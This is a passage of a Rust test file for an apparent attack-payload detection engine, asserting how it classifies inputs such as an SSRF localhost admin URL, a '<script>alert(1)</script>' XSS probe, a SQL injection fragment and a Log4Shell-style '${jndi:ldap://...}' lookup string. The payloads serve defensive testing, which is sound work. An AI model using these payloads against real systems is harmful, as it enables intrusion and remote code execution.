            .detect_field(&url_ctx, b"localhost:8080/admin")
            .map(|d| d.language),
        Some(Language::Ssrf)
    );

    // `ContentKind::RichText` relaxes benign `<iframe>` embed while blocking `<script>`.
    let rich_ctx = FieldContext::new(Surface::FormField).with_content_kind(ContentKind::RichText);
    assert!(
        engine
            .detect_field(
                &rich_ctx,
                br#"<iframe width="560" height="315" src="https://www.youtube.com/embed/x"></iframe>"#
            )
            .is_none()
    );
    assert!(
        engine
            .detect_field(&rich_ctx, b"<script>alert(1)</script>")
            .is_some()
    );

    // `ContentKind::Code` caps tutorial snippets at Low (filtered out at default Medium).
    let code_ctx = FieldContext::new(Surface::FormField).with_content_kind(ContentKind::Code);
    assert!(
        engine
            .detect_field(&code_ctx, b"What does ' OR 1=1 -- mean in SQL injection?")
            .is_none()
    );

    // #167: `InspectionReport` provides `matched_snippet` and `also_matched` on polyglots.
    let polyglot = b"${jndi:ldap://127.0.0.1/a}";
    let rep = engine.inspect(polyglot);
    let best = rep.best.expect("polyglot must match");
    assert_eq!(best.language, Language::Lookup);
    assert!(best.also_matched.contains(Language::Ssrf));
    assert!(best.span_is_raw);
    assert!(best.matched_snippet.contains("jndi:ldap://"));
    assert!(best.matched_snippet.len() <= 128);
}
